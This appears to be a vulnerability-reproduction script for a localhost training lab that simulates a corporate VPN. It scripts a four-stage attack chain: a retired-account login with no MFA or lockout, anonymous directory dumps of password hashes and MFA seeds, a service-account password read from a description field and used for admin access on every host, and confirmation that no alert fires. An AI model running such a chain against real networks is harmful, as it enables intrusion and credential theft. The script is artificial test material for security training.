#!/usr/bin/env bash
# main ブランチ（脆弱な構成）で、4つの層の弱点がそろって成り立つことを確かめる。
# 送り先は 127.0.0.1 の教材用 VPN 入口だけ。第三者のシステムには絶対に向けないこと。
set -euo pipefail

cd "$(dirname "$0")/.."
# 版名（variant）は見ない：修正済みの構成に当てたときは、実際の弱点の確認で失敗させるため
PORT="${LAB_PORT:-24700}"
BASE_URL="http://127.0.0.1:${PORT}"

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-lab-d203-vpn" and d.get("directory_ok") is True and d.get("hosts_ok") is True else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-lab-d203-vpn did not become ready on ${BASE_URL}" >&2
  exit 1
fi
for svc in vpn directory servers; do
  if [[ -z "$(docker compose ps -q "$svc")" ]]; then
    echo "ERROR: container for service '${svc}' is not running in this compose project" >&2
    exit 1
  fi
done

python3 - "$BASE_URL" <<'PY'
import json, re, sys, urllib.error, urllib.request

BASE = sys.argv[1]


def call(method, path, payload=None, headers=None):
    data = json.dumps(payload).encode() if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            raw, st = r.read(), r.status
    except urllib.error.HTTPError as e:
        raw, st = e.read(), e.code
    try:
        return st, json.loads(raw.decode("utf-8"))
    except Exception:
        return st, {}


def fail(msg):
    sys.exit(f"FAIL: {msg}")


def login(user, pw, otp=None):
    body = {"username": user, "password": pw}
    if otp is not None:
        body["otp"] = otp
    return call("POST", "/vpn/login", body)


print("=== [1] VPN entry: retired account, password-only login, no lockout ===")
st, b = login("suzuki.ichiro", "Suzuki-Old-Pass-03")
if st != 200 or not b.get("session"):
    fail(f"retired account login expected 200 with session, got {st} {b}")
attacker = {"X-Vpn-Session": b["session"]}
st, b = login("yamada.taro", "Yamada-Lab-Pass-01")
if st != 200 or not b.get("session"):
    fail(f"password-only login (no otp) expected 200, got {st} {b}")
for _ in range(6):
    st, _b = login("sato.hanako", "wrong-password")
    if st != 401:
        fail(f"wrong password expected 401, got {st}")
st, b = login("sato.hanako", "Sato-Lab-Pass-02")
if st != 200 or not b.get("session"):
    fail(f"login after 6 failures expected 200 (no lockout), got {st} {b}")
print("REPRODUCED [1]: retired 'suzuki.ichiro' got a VPN session; password-only (no MFA) login works; 6 failures do not lock.")

print("=== [2] Directory: anonymous search & bulk export expose secrets ===")
st, b = call("GET", "/tunnel/directory/ldap/search?filter=", headers=attacker)
entries = b.get("entries") or []
if st != 200 or len(entries) != 7:
    fail(f"anonymous directory search expected 200 with 7 entries, got {st} {len(entries)}")
if not all("password_hash" in e and "mfa_seed" in e for e in entries):
    fail("expected password_hash and mfa_seed attributes in anonymous search result")
svc = next((e for e in entries if e.get("username") == "svc_lab_backup"), None)
m = re.search(r"初期パスワード: ([^（\s]+)", (svc or {}).get("description", ""))
if not m:
    fail("expected service account password in description attribute")
svc_pw = m.group(1)
st, b = call("GET", "/tunnel/directory/ldap/export", headers=attacker)
if st != 200 or b.get("count") != 7 or not all("password_hash" in e for e in b.get("entries", [])):
    fail(f"bulk export expected 200 with 7 full entries, got {st} count={b.get('count')}")
print(f"REPRODUCED [2]: anonymous search returned 7 entries with password_hash/mfa_seed; service account password found in description; export dumped {b['count']} entries.")

print("=== [3] Lateral movement: host scan, service account admin on every host ===")
st, b = call("GET", "/tunnel/servers/hosts", headers=attacker)
hosts = [h.get("host") for h in b.get("hosts", [])]
if st != 200 or hosts != ["srv-file01", "srv-erp01", "srv-backup01", "pc-sales01"]:
    fail(f"host enumeration expected 4 hosts, got {st} {hosts}")
for h in hosts:
    st, b = call("GET", f"/tunnel/servers/hosts/{h}/ping", headers=attacker)
    if st != 200 or b.get("alive") is not True:
        fail(f"ping {h} expected 200, got {st}")
tampered = 0
for h in hosts:
    st, b = call("POST", f"/tunnel/servers/hosts/{h}/login", {"username": "svc_lab_backup", "password": svc_pw}, attacker)
    if st != 200 or b.get("role") != "admin":
        fail(f"service account login to {h} expected admin, got {st} {b}")
    st, b = call("POST", f"/tunnel/servers/hosts/{h}/admin/mark_tampered", {}, {**attacker, "Authorization": f"Bearer {b['token']}"})
    if st != 200 or b.get("tampered", 0) < 1:
        fail(f"mark_tampered on {h} expected success, got {st} {b}")
    tampered += b["tampered"]
st, b = call("POST", "/tunnel/servers/hosts/srv-backup01/login", {"username": "yamada.taro", "password": "Yamada-Lab-Pass-01"}, attacker)
if st != 200:
    fail(f"staff login to backup server expected 200 (no host ACL), got {st}")
print(f"REPRODUCED [3]: scanned 4 hosts through the VPN; leaked service account was admin on all 4 and marked {tampered} files (simulation only); staff could log into srv-backup01.")

print("=== [4] Detection & isolation: nothing notices, session keeps working ===")
soc = {"X-Soc-Token": "soc_demo_token_change_me"}
st, b = call("GET", "/soc/events", headers=soc)
if st != 200 or len(b.get("events", [])) < 10:
    fail(f"expected tunnel events to be recorded, got {st} {len(b.get('events', []))}")
st, b = call("GET", "/soc/alerts", headers=soc)
if st != 200 or b.get("alerts") != []:
    fail(f"expected zero alerts on vulnerable main, got {st} {b}")
st, b = call("GET", "/tunnel/servers/hosts/srv-file01/ping", headers=attacker)
if st != 200:
    fail(f"attacker session expected to keep working (no isolation), got {st}")
print("REPRODUCED [4]: events were recorded but 0 alerts were raised and the attacker session was never isolated.")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
